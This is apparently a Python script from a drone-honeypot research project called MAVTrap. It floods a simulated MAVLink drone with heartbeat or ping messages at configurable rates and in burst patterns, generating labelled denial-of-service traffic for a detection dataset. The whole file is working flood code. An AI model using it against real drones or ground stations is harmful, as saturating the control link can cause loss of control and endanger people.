#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
MAVTrap — Generateur d'attaque DoS (deni de service par saturation).

L'attaquant se connecte au FAUX drone expose par le honeypot (port 14560)
et envoie un flot massif de messages MAVLink pour saturer le canal.
Tout passe par le honeypot, qui journalise le flot comme trafic a2d.

Signature attendue : direction a2d fortement dominante (inverse du trafic
legitime ou le drone domine en d2a) et debit eleve.

PARAMETRAGE (essentiel pour la variete de la classe) :
  --rate N      messages par seconde vises (intensite du flood)
  --pattern     continuous (flot regulier) | burst (rafales)
  --msg         heartbeat | ping (type de message du flood)
  --duration    duree en secondes

Inclure des intensites basses (proches du trafic normal) ET hautes evite
que la classe DoS ne soit trivialement separable par le seul volume.

Cadre : environnement entierement simule (SITL), aucun systeme reel.

Lancement type :
  python3 attacks/dos_flood.py --conn tcp:127.0.0.1:14560 \
          --rate 300 --pattern continuous --msg heartbeat --duration 150
"""

from __future__ import annotations

import argparse
import sys
import time
from pathlib import Path

HERE = Path(__file__).resolve()
PROJECT_ROOT = HERE.parent.parent
sys.path.insert(0, str(PROJECT_ROOT))

import config  # noqa: E402
from pymavlink import mavutil  # noqa: E402


def build_flood_buffer(master, msg_kind: str) -> bytes:
    """Pre-encode une fois le message a repeter, pour un flood efficace."""
    mav = master.mav
    if msg_kind == "ping":
        msg = mav.ping_encode(int(time.time() * 1e6) & 0xFFFFFFFF, 0, 0, 0)
    else:  # heartbeat par defaut
        msg = mav.heartbeat_encode(
            mavutil.mavlink.MAV_TYPE_GCS,
            mavutil.mavlink.MAV_AUTOPILOT_INVALID, 0, 0, 0,
        )
    return msg.pack(mav)


def flood(master, buf: bytes, rate: int, pattern: str, duration: float) -> int:
    deadline = time.time() + duration
    sent = 0

    if pattern == "burst":
        # Rafales : envoyer 'rate' messages d'un coup, puis pause ~1 s.
        burst_size = max(20, rate if rate > 0 else 500)
        while time.time() < deadline:
            for _ in range(burst_size):
                try:
                    master.write(buf)
                    sent += 1
                except Exception:
                    pass
            time.sleep(1.0)
    else:
        # Flot continu reparti regulierement.
        if rate <= 0:
            while time.time() < deadline:
                try:
                    master.write(buf)
                    sent += 1
                except Exception:
                    pass
        else:
            tick = 0.02  # 50 tranches par seconde
            per_tick = max(1, int(rate * tick))
            while time.time() < deadline:
                t0 = time.time()
                for _ in range(per_tick):
                    try:
                        master.write(buf)
                        sent += 1
                    except Exception:
                        pass
                dt = time.time() - t0
                if dt < tick:
                    time.sleep(tick - dt)
    return sent


def main() -> int:
    ap = argparse.ArgumentParser(description="MAVTrap — attaque DoS (flood)")
    ap.add_argument("--conn", default=config.HONEYPOT_CONNECTION,
                    help="connexion au honeypot (la cible apparente)")
    ap.add_argument("--rate", type=int, default=300,
                    help="messages/seconde vises (0 = max possible)")
    ap.add_argument("--pattern", default="continuous",
                    choices=["continuous", "burst"])
    ap.add_argument("--msg", default="heartbeat",
                    choices=["heartbeat", "ping"])
    ap.add_argument("--duration", type=float, default=150.0)
    args = ap.parse_args()

    print("=" * 60)
    print("MAVTrap — attaque DoS (saturation)")
    print(f"  cible    : {args.conn}  (le honeypot)")
    print(f"  rate     : {args.rate} msg/s   pattern : {args.pattern}")
    print(f"  message  : {args.msg}          duree   : {args.duration} s")
    print("=" * 60)

    try:
        master = mavutil.mavlink_connection(args.conn)
    except Exception as exc:
        print(f"ECHEC : connexion impossible ({exc}). Honeypot lance ?")
        return 1

    # On confirme la presence du drone leurre, sans bloquer si pas de HB.
    hb = master.wait_heartbeat(timeout=10)
    if hb is not None:
        print(f"[dos] drone leurre detecte (systeme {master.target_system}).")
    else:
        print("[dos] pas de HEARTBEAT, on lance le flood quand meme.")

    buf = build_flood_buffer(master, args.msg)
    print("[dos] debut du flood...")
    t0 = time.time()
    sent = flood(master, buf, args.rate, args.pattern, args.duration)
    elapsed = max(1e-9, time.time() - t0)

    print("-" * 60)
    print(f"[dos] flood termine : {sent} messages envoyes en {elapsed:.1f}s "
          f"(~{sent/elapsed:.0f} msg/s reel).")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
